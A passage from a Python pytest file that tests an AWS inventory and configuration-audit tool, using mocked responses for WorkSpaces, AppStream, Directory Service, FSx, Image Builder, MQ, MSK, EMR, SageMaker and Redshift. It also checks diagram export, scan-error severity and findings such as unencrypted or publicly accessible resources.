    write_network_sheet(wb2.active, res, [d], "", openpyxl.styles.Font)
    assert len(wb2.active._images) == 1 and wb2.active._images[0].width == d.width

    text = drawio_path.read_text(encoding="utf-8")
    assert "sitrep" not in text.lower()
    root = ET.fromstring(text)
    pages = root.findall("diagram")
    assert len(pages) == 1 and pages[0].get("name") == f"123456789012 {REGION}"
    values = {c.get("value") for c in root.iter("mxCell")}
    assert any("10.20.1.0/24" in (v or "") for v in values) and "CUI" in values
    assert any("prod-<b>&" in (v or "") for v in values)
    cells = [c for c in root.iter("mxCell")]
    assert len({c.get("id") for c in cells}) == len(cells)
    styles = [c.get("style") or "" for c in cells]
    used = {n for s in styles for n in re.findall(r"mxgraph\.aws4\.([A-Za-z0-9_]+)", s)}
    assert used and used <= drawio.AWS4_NAMES
    assert any("grIcon=mxgraph.aws4.group_vpc2" in s for s in styles)
    assert any("group_security_group" in s and "7AA116" in s for s in styles)       # the public subnet
    assert any("resIcon=mxgraph.aws4.ec2;" in s for s in styles)                    # the instance
    assert any("resIcon=mxgraph.aws4.internet_gateway;" in s for s in styles)
    assert any("resIcon=mxgraph.aws4.nat_gateway;" in s for s in styles)
    assert ids["pub"] in text

    bare = run_scan(AwsContext(), select(["s3_buckets"]), [REGION], quiet=True)
    (tmp_path / "bare").mkdir()
    bout = write_all(bare, tmp_path / "bare", ["xlsx", "html"], "Bare")
    assert not [p for p in bout if p.suffix == ".drawio"]
    bx = next(p for p in bout if p.suffix == ".xlsx" and "Scan Errors" not in p.name)
    assert "Network Diagram" not in openpyxl.load_workbook(bx).sheetnames
    assert "xl/media/image1.png" not in zipfile.ZipFile(bx).namelist()


# ---- WorkSpaces, AppStream, Directory Service, FSx, Image Builder --------------------------------

def _ago(days):
    from datetime import timedelta
    return datetime.now(timezone.utc) - timedelta(days=days)


def _ws(wid, user, state="AVAILABLE", os_name="WINDOWS_10", enc=True, **extra):
    return {"WorkspaceId": wid, "UserName": user, "ComputerName": f"PC-{wid}", "State": state, "BundleId": "wsb-aaaaaaaaa",
            "DirectoryId": "d-1234567890", "SubnetId": "subnet-1", "IpAddress": "10.0.0.5",
            "RootVolumeEncryptionEnabled": enc, "UserVolumeEncryptionEnabled": enc,
            "WorkspaceProperties": {"OperatingSystemName": os_name, "RunningMode": "AUTO_STOP",
                                    "ComputeTypeName": "STANDARD", "RootVolumeSizeGib": 80, "UserVolumeSizeGib": 50},
            **extra}


def _fake_workspaces(monkeypatch, items, conn):
    monkeypatch.setitem(AWS_FAKES, "DescribeWorkspaces", {"Workspaces": items})
    monkeypatch.setitem(AWS_FAKES, "DescribeWorkspacesConnectionStatus", {"WorkspacesConnectionStatus": conn})
    monkeypatch.setitem(AWS_FAKES, "DescribeWorkspaceBundles", {"Bundles": [
        {"BundleId": "wsb-aaaaaaaaa", "Name": "Standard with Windows 10", "ComputeType": {"Name": "STANDARD"}}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeWorkspaceDirectories", {"Directories": [
        {"DirectoryId": "d-1234567890", "DirectoryName": "corp.example.com", "State": "REGISTERED"}]})


@mock_aws
def test_workspaces_collector_rows_and_failed_connection_status(monkeypatch):
    _fake_workspaces(monkeypatch, [_ws("ws-aaaaaaaaa", "alice"), _ws("ws-bbbbbbbbb", "bob", "STOPPED", "UBUNTU_22_04")], [
        {"WorkspaceId": "ws-aaaaaaaaa", "ConnectionState": "CONNECTED", "LastKnownUserConnectionTimestamp": _ago(3)},
        {"WorkspaceId": "ws-bbbbbbbbb", "ConnectionState": "DISCONNECTED", "LastKnownUserConnectionTimestamp": _ago(90)}])
    res = run_scan(AwsContext(), select(["workspaces"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    r = {x["WorkspaceId"]: x for x in res.rows["workspaces"]}
    a, b = r["ws-aaaaaaaaa"], r["ws-bbbbbbbbb"]
    assert (a["UserName"], a["Bundle"], a["OS"], a["RunningMode"], a["ComputeType"]) == (
        "alice", "Standard with Windows 10", "Windows 10", "AUTO_STOP", "STANDARD")
    assert (a["RootVolumeGiB"], a["UserVolumeGiB"], a["DirectoryName"], a["ConnectionState"]) == (
        80, 50, "corp.example.com", "CONNECTED")
    assert a["DaysSinceUserConnection"] == 3 and b["DaysSinceUserConnection"] == 90 and b["OS"] == "Ubuntu 22.04"
    assert a["_subnets"] == ["subnet-1"]

    def denied(_params):
        from botocore.exceptions import ClientError
        raise ClientError({"Error": {"Code": "AccessDeniedException", "Message": "no"}}, "DescribeWorkspacesConnectionStatus")
    monkeypatch.setitem(AWS_FAKES, "DescribeWorkspacesConnectionStatus", denied)
    res = run_scan(AwsContext(), select(["workspaces"]), [REGION], quiet=True)
    assert [x["ConnectionState"] for x in res.rows["workspaces"]] == ["<not readable>"] * 2     # rows kept
    assert any(e["Code"] == "AccessDeniedException" and e["Severity"] == "partial" for e in res.errors)


@mock_aws
def test_appstream_collector_looks_up_only_the_images_in_use(monkeypatch):
    asked = []
    monkeypatch.setitem(AWS_FAKES, "DescribeFleets", {"Fleets": [{
        "Name": "apps", "State": "RUNNING", "FleetType": "ON_DEMAND", "InstanceType": "stream.standard.medium",
        "Platform": "WINDOWS_SERVER_2019", "ImageName": "base-2019", "ImageArn": "arn:aws:appstream:us-east-1:1:image/base-2019",
        "MaxUserDurationInSeconds": 36000, "VpcConfig": {"SubnetIds": ["subnet-1"], "SecurityGroupIds": ["sg-1"]},
        "ComputeCapacityStatus": {"Desired": 2}}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeImageBuilders", {"ImageBuilders": [{
        "Name": "builder", "State": "STOPPED", "InstanceType": "stream.standard.medium", "Platform": "WINDOWS_SERVER_2019",
        "ImageArn": "arn:aws:appstream:us-east-1:1:image/base-2019", "AppstreamAgentVersion": "01-01-2024",
        "LatestAppstreamAgentVersion": "FALSE"}]})

    def images(params):
        asked.append(params)
        return {"Images": [{"Name": "base-2019", "Arn": "arn:aws:appstream:us-east-1:1:image/base-2019",
                            "Platform": "WINDOWS_SERVER_2019", "CreatedTime": _ago(400),
                            "PublicBaseImageReleasedDate": _ago(200)}]}
    monkeypatch.setitem(AWS_FAKES, "DescribeImages", images)
    res = run_scan(AwsContext(), select(["appstream"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    assert asked == [{"Arns": ["arn:aws:appstream:us-east-1:1:image/base-2019"]}]      # one ARN, never the public list
    rows = {x["Kind"]: x for x in res.rows["appstream"]}
    f, b = rows["Fleet"], rows["Image builder"]
    assert (f["Name"], f["State"], f["FleetType"], f["MaxUserDurationHours"], f["Subnets"]) == (
        "apps", "RUNNING", "ON_DEMAND", 10.0, "subnet-1")
    assert f["ImageAgeDays"] == 200 and f["Platform"] == "WINDOWS_SERVER_2019" and f["ImageFound"]    # base release date
    assert b["AgentVersion"] == "01-01-2024" and b["AgentLatest"] is False


@mock_aws
def test_directory_service_collector(monkeypatch):
    monkeypatch.setitem(AWS_FAKES, "DescribeDirectories", {"DirectoryDescriptions": [
        {"DirectoryId": "d-1234567890", "Name": "corp.example.com", "ShortName": "CORP", "Type": "MicrosoftAD",
         "Edition": "Standard", "Stage": "Active", "SsoEnabled": False, "DnsIpAddrs": ["10.0.0.2", "10.0.1.2"],
         "DesiredNumberOfDomainControllers": 2,
         "VpcSettings": {"VpcId": "vpc-1", "SubnetIds": ["subnet-1", "subnet-2"], "AvailabilityZones": ["us-east-1a", "us-east-1b"]}},
        {"DirectoryId": "d-0987654321", "Name": "onprem.example.com", "Type": "ADConnector", "Size": "Small",
         "Stage": "Impaired", "StageReason": "DNS unreachable",
         "ConnectSettings": {"VpcId": "vpc-1", "SubnetIds": ["subnet-1"], "ConnectIps": ["10.0.0.9"]}}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeDomainControllers", {"DomainControllers": [
        {"DomainControllerId": "dc-1", "Status": "Active"}, {"DomainControllerId": "dc-2", "Status": "Impaired"}]})
    res = run_scan(AwsContext(), select(["ds"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    r = {x["DirectoryId"]: x for x in res.rows["ds"]}
    ad, con = r["d-1234567890"], r["d-0987654321"]
    assert (ad["Type"], ad["Edition"], ad["VpcId"], ad["DnsIpAddrs"], ad["SubnetIds"]) == (
        "MicrosoftAD", "Standard", "vpc-1", "10.0.0.2, 10.0.1.2", "subnet-1, subnet-2")
    assert (ad["DesiredControllers"], ad["DomainControllers"], ad["ControllersActive"]) == (2, 2, 1)
    assert con["VpcId"] == "vpc-1" and con["DomainControllers"] == "" and con["Stage"] == "Impaired"   # connector settings


@mock_aws
def test_fsx_collector_each_type(monkeypatch):
    monkeypatch.setitem(AWS_FAKES, "DescribeFileSystems", {"FileSystems": [
        {"FileSystemId": "fs-0123456789abcdef0", "FileSystemType": "WINDOWS", "Lifecycle": "AVAILABLE", "StorageCapacity": 600,
         "StorageType": "SSD", "VpcId": "vpc-1", "SubnetIds": ["subnet-1", "subnet-2"], "KmsKeyId": "arn:aws:kms:x:1:key/k",
         "DNSName": "fs-0123456789abcdef0.corp.example.com", "Tags": [{"Key": "Name", "Value": "shares"}],
         "WindowsConfiguration": {"ActiveDirectoryId": "d-1234567890", "DeploymentType": "MULTI_AZ_1", "ThroughputCapacity": 32,
                                  "WeeklyMaintenanceStartTime": "1:05:00", "AutomaticBackupRetentionDays": 7,
                                  "DailyAutomaticBackupStartTime": "02:00"}},
        {"FileSystemId": "fs-0123456789abcdef1", "FileSystemType": "LUSTRE", "Lifecycle": "AVAILABLE", "StorageCapacity": 1200,
         "LustreConfiguration": {"DeploymentType": "SCRATCH_2", "WeeklyMaintenanceStartTime": "2:00:00"}},
        {"FileSystemId": "fs-0123456789abcdef2", "FileSystemType": "ONTAP", "Lifecycle": "AVAILABLE", "StorageCapacity": 1024,
         "OntapConfiguration": {"DeploymentType": "SINGLE_AZ_2", "ThroughputCapacityPerHAPair": 384,
                                "AutomaticBackupRetentionDays": 0}}]})
    res = run_scan(AwsContext(), select(["fsx"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    r = {x["FileSystemId"][-1]: x for x in res.rows["fsx"]}
    w, lu, on = r["0"], r["1"], r["2"]
    assert (w["Name"], w["Type"], w["StorageGiB"], w["DeploymentType"], w["ThroughputMBps"], w["WeeklyMaintenance"],
            w["BackupRetentionDays"], w["DailyBackupStart"], w["ActiveDirectory"], w["SubnetIds"]) == (
        "shares", "WINDOWS", 600, "MULTI_AZ_1", 32, "1:05:00", 7, "02:00", "d-1234567890", "subnet-1, subnet-2")
    assert w["KmsKey"].endswith("key/k") and lu["KmsKey"] == "service-managed key"
    assert lu["BackupRetentionDays"] == "" and on["BackupRetentionDays"] == 0 and on["ThroughputMBps"] == 384


@mock_aws
def test_imagebuilder_collector_latest_and_last_successful_build(monkeypatch):
    arn = "arn:aws:imagebuilder:us-east-1:123456789012:image-pipeline/golden"
    monkeypatch.setitem(AWS_FAKES, "ListImagePipelines", {"imagePipelineList": [{
        "arn": arn, "name": "golden", "status": "ENABLED", "platform": "Linux", "lastRunStatus": "FAILED",
        "schedule": {"scheduleExpression": "cron(0 0 ? * sun *)", "pipelineExecutionStartCondition":
                     "EXPRESSION_MATCH_AND_DEPENDENCY_UPDATES_AVAILABLE"},
        "imageRecipeArn": "arn:aws:imagebuilder:us-east-1:123456789012:image-recipe/base/1.0.0",
        "infrastructureConfigurationArn": "arn:aws:imagebuilder:us-east-1:123456789012:infrastructure-configuration/infra",
        "consecutiveFailures": 2, "dateCreated": "2025-01-01T00:00:00.000Z"}]})
    fmt = lambda d: _ago(d).strftime("%Y-%m-%dT%H:%M:%S.000Z")      # noqa: E731
    monkeypatch.setitem(AWS_FAKES, "ListImagePipelineImages", {"imageSummaryList": [
        {"arn": "i1", "dateCreated": fmt(2), "state": {"status": "FAILED"}},
        {"arn": "i2", "dateCreated": fmt(45), "state": {"status": "AVAILABLE"}},
        {"arn": "i3", "dateCreated": fmt(80), "state": {"status": "AVAILABLE"}}]})
    res = run_scan(AwsContext(), select(["imagebuilder"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    p = res.rows["imagebuilder"][0]
    assert (p["PipelineName"], p["Status"], p["Schedule"], p["LastRunStatus"], p["ImageRecipe"], p["InfrastructureConfig"]) == (
        "golden", "ENABLED", "cron(0 0 ? * sun *)", "FAILED", "base", "infra")
    assert p["LatestBuildStatus"] == "FAILED" and p["LastSuccessDays"] == 45 and p["ConsecutiveFailures"] == 2


def test_imagebuilder_pager_follows_the_lowercase_token_without_a_paginator():
    from cloudsitrep.collectors.patchops import _paged

    class Old:      # an SDK without Image Builder paginators
        calls = []
        def can_paginate(self, op): return False  # noqa: E704
        def list_image_pipelines(self, **kw):
            self.calls.append(kw)
            return {"imagePipelineList": [{"name": "a"}], "nextToken": "t"} if not kw else {"imagePipelineList": [{"name": "b"}]}
    old = Old()
    assert [p["name"] for p in _paged(old, "list_image_pipelines", "imagePipelineList")] == ["a", "b"]
    assert old.calls[1] == {"nextToken": "t"}


def test_end_user_ops_checks_positive_and_negative():
    from cloudsitrep.morechecks import WORKSPACE_IDLE_DAYS
    res = _synthetic({
        "workspaces": [
            {"WorkspaceId": "ws-idle", "UserName": "idle", "State": "AVAILABLE", "RunningMode": "ALWAYS_ON",
             "LastUserConnection": _ago(WORKSPACE_IDLE_DAYS + 5), "RootVolumeEncrypted": True, "UserVolumeEncrypted": True},
            {"WorkspaceId": "ws-bad", "UserName": "bad", "State": "UNHEALTHY", "LastUserConnection": _ago(1),
             "RootVolumeEncrypted": True, "UserVolumeEncrypted": False},
            {"WorkspaceId": "ws-err", "UserName": "err", "State": "ERROR", "ErrorCode": "X", "RootVolumeEncrypted": None},
            {"WorkspaceId": "ws-ok", "UserName": "ok", "State": "AVAILABLE", "LastUserConnection": _ago(5),
             "RootVolumeEncrypted": True, "UserVolumeEncrypted": True}],
        "appstream": [
            {"Kind": "Fleet", "Name": "old", "ImageName": "i", "ImageAgeDays": 400},
            {"Kind": "Image builder", "Name": "oldb", "ImageName": "i", "ImageAgeDays": 400},
            {"Kind": "Fleet", "Name": "fresh", "ImageName": "j", "ImageAgeDays": 10},
            {"Kind": "Fleet", "Name": "unknown", "ImageName": "k", "ImageAgeDays": None}],
        "fsx": [{"FileSystemId": "fs-off", "Type": "WINDOWS", "Lifecycle": "AVAILABLE", "BackupRetentionDays": 0},
                {"FileSystemId": "fs-on", "Type": "WINDOWS", "Lifecycle": "AVAILABLE", "BackupRetentionDays": 7},
                {"FileSystemId": "fs-scratch", "Type": "LUSTRE", "Lifecycle": "AVAILABLE", "BackupRetentionDays": ""}],
        "ds": [{"DirectoryId": "d-bad", "Name": "a.example.com", "Type": "MicrosoftAD", "Stage": "Impaired", "StageReason": "dc down"},
               {"DirectoryId": "d-ok", "Name": "b.example.com", "Type": "MicrosoftAD", "Stage": "Active"}],
        "imagebuilder": [
            {"PipelineName": "off", "Status": "DISABLED", "ConsecutiveFailures": 3, "_builds_read": True, "LastSuccessDays": 10},
            {"PipelineName": "stale", "Status": "ENABLED", "LastSuccessDays": 60, "_builds_read": True, "Schedule": "cron(x)",
             "Created": _ago(500)},
            {"PipelineName": "never", "Status": "ENABLED", "LastSuccessDays": "", "_builds_read": True, "Created": _ago(500)},
            {"PipelineName": "new", "Status": "ENABLED", "LastSuccessDays": "", "_builds_read": True, "Created": _ago(3)},
            {"PipelineName": "fine", "Status": "ENABLED", "LastSuccessDays": 4, "_builds_read": True, "Created": _ago(500)},
            {"PipelineName": "unread", "Status": "ENABLED", "LastSuccessDays": "", "_builds_read": False, "Created": _ago(500)}]})
    found, by = _findings(res)
    hits = lambda check: {f.resource: f for f in found if f.check == check}   # noqa: E731
    idle = hits("WorkSpace not connected for 60+ days")
    assert set(idle) == {"ws-idle"} and "ALWAYS_ON" in idle["ws-idle"].detail and idle["ws-idle"].action
    assert set(hits("WorkSpace in an error or unhealthy state")) == {"ws-bad", "ws-err"}
    enc = hits("WorkSpace volume not encrypted")
    assert set(enc) == {"ws-bad"} and enc["ws-bad"].severity == "Medium" and "user volume" in enc["ws-bad"].detail
    stale = hits("AppStream image older than 90 days")
    assert set(stale) == {"old", "oldb"} and stale["old"].severity == "Medium" and stale["oldb"].severity == "Low"
    assert set(hits("FSx automatic backups off")) == {"fs-off"} and hits("FSx automatic backups off")["fs-off"].severity == "High"
    ds = hits("Directory Service directory not Active")
    assert set(ds) == {"d-bad"} and ds["d-bad"].severity == "High" and "dc down" in ds["d-bad"].detail
    ib = hits("Image Builder pipeline disabled or not building")
    assert set(ib) == {"off", "stale", "never"} and all(f.severity == "Medium" for f in ib.values())
    assert by["Image Builder pipeline disabled or not building"].checked == 6
    assert all(f.action for f in found if f.resource in ("fs-off", "d-bad", "off", "old", "ws-bad"))


def test_workspaces_in_end_of_support_and_run_state():
    from cloudsitrep import export as ex
    from cloudsitrep.lifecycle import PAST, SOON, support_rows
    from cloudsitrep.osinfo import support_status
    assert support_status("Windows Server 2016", __import__("datetime").date(2026, 12, 15)).startswith("Support ends")
    rows = [{"WorkspaceId": "ws-1", "UserName": "a", "State": "AVAILABLE", "OS": "Windows Server 2016",
             "OSSupport": "Support ends 2027-01-12"},
            {"WorkspaceId": "ws-2", "UserName": "b", "State": "STOPPED", "OS": "Ubuntu 18.04",
             "OSSupport": "End of standard support (Ubuntu Pro extends) (2023-05-31)"},
            {"WorkspaceId": "ws-3", "UserName": "c", "State": "AVAILABLE", "OS": "Windows 11", "OSSupport": ""}]
    res = _synthetic({"workspaces": rows})
    sup = {r["Resource"]: r for r in support_rows(res)}
    assert set(sup) == {"ws-1", "ws-2"} and sup["ws-1"]["ResourceType"] == "WorkSpace"
    assert (sup["ws-1"]["Status"], sup["ws-2"]["Status"]) == (SOON, PAST)
    found, _ = _findings(res)
    assert {f.resource: f.severity for f in found if f.check.startswith("WorkSpace operating system")} == {
        "ws-1": "Medium", "ws-2": "High"}
    # run state: WorkSpaces say AVAILABLE / STOPPED in capitals, AppStream RUNNING / STOPPED
    col, groups = ex.run_state_split("workspaces", rows)
    assert col == "State" and groups["running"][0] == 2 and groups["stopped"][0] == 1
    apps = [{"Name": "f", "State": "RUNNING"}, {"Name": "g", "State": "STOPPED"}, {"Name": "h", "State": "STARTING"}]
    assert {k: v[0] for k, v in ex.run_state_split("appstream", apps)[1].items()} == {"running": 2, "stopped": 1}
    assert "workspaces" in ex.all_view_keys() and "end_of_support" in ex.all_view_keys()


@mock_aws
def test_new_services_missing_in_a_region_are_skipped_or_info_not_errors(monkeypatch):
    """GovCloud regions (or any region) where the SDK has no endpoint for a service never get a call, and a
    service that answers 'not enabled' is informational: the scan stays Complete. A code that can also mean bad
    keys or a wrong call is an error."""
    from botocore.exceptions import ClientError
    from cloudsitrep.runner import scan_status
    from cloudsitrep.session import AwsContext as Ctx
    keys = ["workspaces", "appstream", "ds", "fsx", "imagebuilder"]
    real = Ctx.service_regions
    monkeypatch.setattr(Ctx, "service_regions",
                        lambda self, svc: {"us-gov-west-1"} if svc in ("workspaces", "appstream", "ds", "fsx", "imagebuilder")
                        else real(self, svc))
    monkeypatch.setitem(AWS_FAKES, "DescribeWorkspaces", lambda p: pytest.fail("called in a region without the service"))
    res = run_scan(AwsContext(), select(keys), [REGION], quiet=True)
    assert all(res.rows[k] == [] for k in keys) and not res.errors
    monkeypatch.setattr(Ctx, "service_regions", real)

    def refuse(code):
        def call(_params):
            raise ClientError({"Error": {"Code": code, "Message": "not enabled"}}, "DescribeWorkspaces")
        monkeypatch.setitem(AWS_FAKES, "DescribeWorkspaces", call)
        return run_scan(AwsContext(), select(["workspaces"]), [REGION], quiet=True)
    res = refuse("OptInRequired")
    assert [(e["Collector"], e["Severity"]) for e in res.errors] == [("workspaces", "info")]
    assert scan_status(res) == "Complete"
    res = refuse("UnrecognizedClientException")
    assert [(e["Collector"], e["Severity"]) for e in res.errors] == [("workspaces", "error")]
    assert scan_status(res) == "Failed"      # the only task: nothing was read, and the code can mean bad keys
    res = run_scan(AwsContext(), select(["workspaces", "vpcs"]), [REGION], quiet=True)
    assert scan_status(res) == "Partial"     # something else was read


def test_new_collectors_registered_with_policy_actions_and_sheet_notes():
    from cloudsitrep.sections import SHEET_NOTES, section_of
    load_all()
    want = {"workspaces": ("ops", "Compute"), "appstream": ("ops", "Compute"), "ds": ("ops", "Identity & secrets"),
            "fsx": ("ops", "Storage & backup"), "imagebuilder": ("patching", "Patching")}
    policy = json.dumps(iam_policy(["all"]))
    for key, (group, section) in want.items():
        c = COLLECTORS[key]
        assert (c.group, section_of(key)) == (group, section) and key in SHEET_NOTES, key
        assert c.actions and all(a in policy for a in c.actions), key
    for a in ("workspaces:DescribeWorkspacesConnectionStatus", "appstream:DescribeImages", "ds:DescribeDomainControllers",
              "fsx:DescribeFileSystems", "imagebuilder:ListImagePipelineImages"):
        assert a in policy


# ---- Amazon MQ, MSK, EMR, SageMaker notebooks, Redshift ------------------------------------------

def _vpc_bits():
    ec2 = boto3.client("ec2", region_name=REGION)
    vpc = ec2.create_vpc(CidrBlock="10.0.0.0/16")["Vpc"]["VpcId"]
    sub = ec2.create_subnet(VpcId=vpc, CidrBlock="10.0.1.0/24")["Subnet"]["SubnetId"]
    sg = ec2.create_security_group(GroupName="g", Description="d", VpcId=vpc)["GroupId"]
    return sub, sg


@mock_aws
def test_mq_collector_flags_versions_missing_from_the_supported_list(monkeypatch):
    sub, sg = _vpc_bits()
    mq = boto3.client("mq", region_name=REGION)
    for name, eng, ver, pub, auto in (("old", "ACTIVEMQ", "5.15.16", True, False), ("new", "ACTIVEMQ", "5.18.4", False, True),
                                      ("rabbit", "RABBITMQ", "3.13.7", False, True)):
        mq.create_broker(BrokerName=name, EngineType=eng, EngineVersion=ver, HostInstanceType="mq.m5.large",
                         DeploymentMode="SINGLE_INSTANCE", PubliclyAccessible=pub, AutoMinorVersionUpgrade=auto,
                         Users=[{"Username": "u", "Password": "passwordpassword1"}], SubnetIds=[sub], SecurityGroups=[sg])
    monkeypatch.setitem(AWS_FAKES, "DescribeBrokerEngineTypes", {"BrokerEngineTypes": [
        {"EngineType": "ACTIVEMQ", "EngineVersions": [{"Name": "5.19"}, {"Name": "5.18"}, {"Name": "5.17.6"}]},
        {"EngineType": "RABBITMQ", "EngineVersions": [{"Name": "4.2"}, {"Name": "3.13"}]}]})
    res = run_scan(AwsContext(), select(["mq_brokers"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    r = {x["BrokerName"]: x for x in res.rows["mq_brokers"]}
    assert (r["old"]["EngineSupported"], r["new"]["EngineSupported"], r["rabbit"]["EngineSupported"]) == (False, True, True)
    old = r["old"]
    assert (old["Engine"], old["EngineVersion"], old["PubliclyAccessible"], old["AutoMinorVersionUpgrade"],
            old["HostInstanceType"], old["State"], old["MaintenanceWindow"]) == (
        "ACTIVEMQ", "5.15.16", True, False, "mq.m5.large", "RUNNING", "Sunday 00:00")
    assert old["_subnets"] == [sub] and old["_security_groups"] == [sg]
    # an unreadable or empty supported list never flags a broker
    monkeypatch.setitem(AWS_FAKES, "DescribeBrokerEngineTypes", {"BrokerEngineTypes": []})
    res = run_scan(AwsContext(), select(["mq_brokers"]), [REGION], quiet=True)
    assert {x["EngineSupported"] for x in res.rows["mq_brokers"]} == {""}


@mock_aws
def test_msk_collector_provisioned_and_serverless(monkeypatch):
    sub, sg = _vpc_bits()
    kc = boto3.client("kafka", region_name=REGION)
    kc.create_cluster_v2(ClusterName="old", Provisioned={"BrokerNodeGroupInfo": {
        "InstanceType": "kafka.m5.large", "ClientSubnets": [sub]}, "KafkaVersion": "2.8.1", "NumberOfBrokerNodes": 3})
    monkeypatch.setitem(AWS_FAKES, "ListKafkaVersions", {"KafkaVersions": [
        {"Version": "2.8.1", "Status": "DEPRECATED"}, {"Version": "3.9.x", "Status": "ACTIVE"}]})
    res = run_scan(AwsContext(), select(["msk_clusters"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    c = res.rows["msk_clusters"][0]
    assert (c["ClusterName"], c["Type"], c["KafkaVersion"], c["VersionStatus"], c["Brokers"], c["InstanceType"]) == (
        "old", "PROVISIONED", "2.8.1", "DEPRECATED", 3, "kafka.m5.large") and c["_subnets"] == [sub]
    # serverless clusters have no Kafka version and are always TLS
    monkeypatch.setitem(AWS_FAKES, "ListClustersV2", {"ClusterInfoList": [{
        "ClusterName": "srv", "ClusterType": "SERVERLESS", "State": "ACTIVE",
        "Serverless": {"VpcConfigs": [{"SubnetIds": ["subnet-1"], "SecurityGroupIds": ["sg-1"]}]}}]})
    res = run_scan(AwsContext(), select(["msk_clusters"]), [REGION], quiet=True)
    s = res.rows["msk_clusters"][0]
    assert (s["KafkaVersion"], s["VersionStatus"], s["ClientBrokerEncryption"], s["_subnets"]) == (
        "serverless", "", "TLS", ["subnet-1"])


@mock_aws
def test_emr_collector_counts_instances_and_reads_the_auto_termination_policy(monkeypatch):
    emr = boto3.client("emr", region_name=REGION)
    for name, label in (("new", "emr-7.5.0"), ("old", "emr-5.20.0")):
        emr.run_job_flow(Name=name, ReleaseLabel=label, Applications=[{"Name": "Spark"}], Instances={
            "InstanceCount": 3, "MasterInstanceType": "m5.xlarge", "SlaveInstanceType": "m5.xlarge",
            "KeepJobFlowAliveWhenNoSteps": True})
    asked = []

    def policy(params):
        asked.append(params["ClusterId"])
        return {"AutoTerminationPolicy": {"IdleTimeout": 3600}}
    monkeypatch.setitem(AWS_FAKES, "GetAutoTerminationPolicy", policy)
    res = run_scan(AwsContext(), select(["emr_clusters"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    r = {x["Name"]: x for x in res.rows["emr_clusters"]}
    new, old = r["new"], r["old"]
    assert (new["State"], new["ReleaseLabel"], new["Applications"], new["Instances"], new["InstanceTypes"]) == (
        "WAITING", "emr-7.5.0", "Spark", 3, "m5.xlarge")
    assert new["IdleTimeoutSeconds"] == 3600 and old["IdleTimeoutSeconds"] == "n/a (release)"   # 5.20 has no policy API
    assert asked == [new["ClusterId"]] and new["DaysRunning"] == 0
    monkeypatch.setitem(AWS_FAKES, "GetAutoTerminationPolicy", {})       # none attached: the key is absent
    res = run_scan(AwsContext(), select(["emr_clusters"]), [REGION], quiet=True)
    assert {x["Name"]: x["IdleTimeoutSeconds"] for x in res.rows["emr_clusters"]} == {"new": "none", "old": "n/a (release)"}


def test_emr_release_gate_for_auto_termination():
    from cloudsitrep.collectors.datasvc import _has_auto_termination
    assert [_has_auto_termination(x) for x in ("emr-5.29.0", "emr-5.30.0", "emr-5.36.2", "emr-6.0.0", "emr-6.1.0",
                                               "emr-7.5.0", "", "emr-x")] == [False, True, True, False, True, True, False, False]


@mock_aws
def test_sagemaker_notebooks_and_redshift_collectors(monkeypatch):
    sub, sg = _vpc_bits()
    sm = boto3.client("sagemaker", region_name=REGION)
    sm.create_notebook_instance(NotebookInstanceName="nb1", InstanceType="ml.t3.medium", SubnetId=sub, SecurityGroupIds=[sg],
                                RoleArn="arn:aws:iam::123456789012:role/r", PlatformIdentifier="notebook-al2-v1",
                                DirectInternetAccess="Enabled", RootAccess="Enabled")
    real = sm.describe_notebook_instance(NotebookInstanceName="nb1")       # moto leaves out the platform identifier
    real.pop("ResponseMetadata")
    monkeypatch.setitem(AWS_FAKES, "DescribeNotebookInstance", {**real, "PlatformIdentifier": "notebook-al2-v1"})
    rs = boto3.client("redshift", region_name=REGION)
    rs.create_cluster(ClusterIdentifier="rs1", NodeType="dc1.large", MasterUsername="admin", MasterUserPassword="Passw0rdpass1",
                      ClusterType="single-node", PubliclyAccessible=True, Encrypted=False)
    rs.modify_cluster(ClusterIdentifier="rs1", AutomatedSnapshotRetentionPeriod=0)      # moto ignores 0 at creation
    res = run_scan(AwsContext(), select(["sagemaker_notebooks", "redshift_clusters"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    n = res.rows["sagemaker_notebooks"][0]
    assert (n["NotebookName"], n["State"], n["InstanceType"], n["PlatformIdentifier"], n["DirectInternetAccess"],
            n["_subnets"], n["DaysSinceModified"]) == ("nb1", "InService", "ml.t3.medium", "notebook-al2-v1", "Enabled", [sub], 0)
    c = res.rows["redshift_clusters"][0]
    assert (c["ClusterIdentifier"], c["State"], c["NodeType"], c["Encrypted"], c["PubliclyAccessible"],
            c["SnapshotRetentionDays"]) == ("rs1", "available", "dc1.large", False, True, 0)
    found, _ = _findings(res)
    assert {f.check for f in found if f.resource in ("nb1", "rs1")} >= {
        "SageMaker notebook has direct internet access", "SageMaker notebook platform past end of support",
        "Redshift cluster not encrypted", "Redshift cluster publicly accessible", "Redshift automated snapshots off",
        "Redshift cluster on DC1 node type (previous generation)"}


def test_data_service_ops_checks_positive_and_negative():
    from cloudsitrep.morechecks import EMR_IDLE_DAYS, NOTEBOOK_IDLE_DAYS
    res = _synthetic({
        "mq_brokers": [
            {"BrokerName": "bad", "Engine": "ACTIVEMQ", "EngineVersion": "5.15.16", "PubliclyAccessible": True,
             "AutoMinorVersionUpgrade": False, "EngineSupported": False},
            {"BrokerName": "good", "Engine": "RABBITMQ", "EngineVersion": "3.13", "PubliclyAccessible": False,
             "AutoMinorVersionUpgrade": True, "EngineSupported": True},
            {"BrokerName": "unknown", "Engine": "RABBITMQ", "EngineVersion": "3.13", "PubliclyAccessible": None,
             "AutoMinorVersionUpgrade": None, "EngineSupported": ""}],
        "msk_clusters": [
            {"ClusterName": "plain", "Type": "PROVISIONED", "KafkaVersion": "2.8.1", "VersionStatus": "DEPRECATED",
             "ClientBrokerEncryption": "PLAINTEXT", "InClusterEncryption": True},
            {"ClusterName": "mixed", "Type": "PROVISIONED", "KafkaVersion": "3.9.x", "VersionStatus": "ACTIVE",
             "ClientBrokerEncryption": "TLS", "InClusterEncryption": False},
            {"ClusterName": "tls", "Type": "PROVISIONED", "KafkaVersion": "3.9.x", "VersionStatus": "ACTIVE",
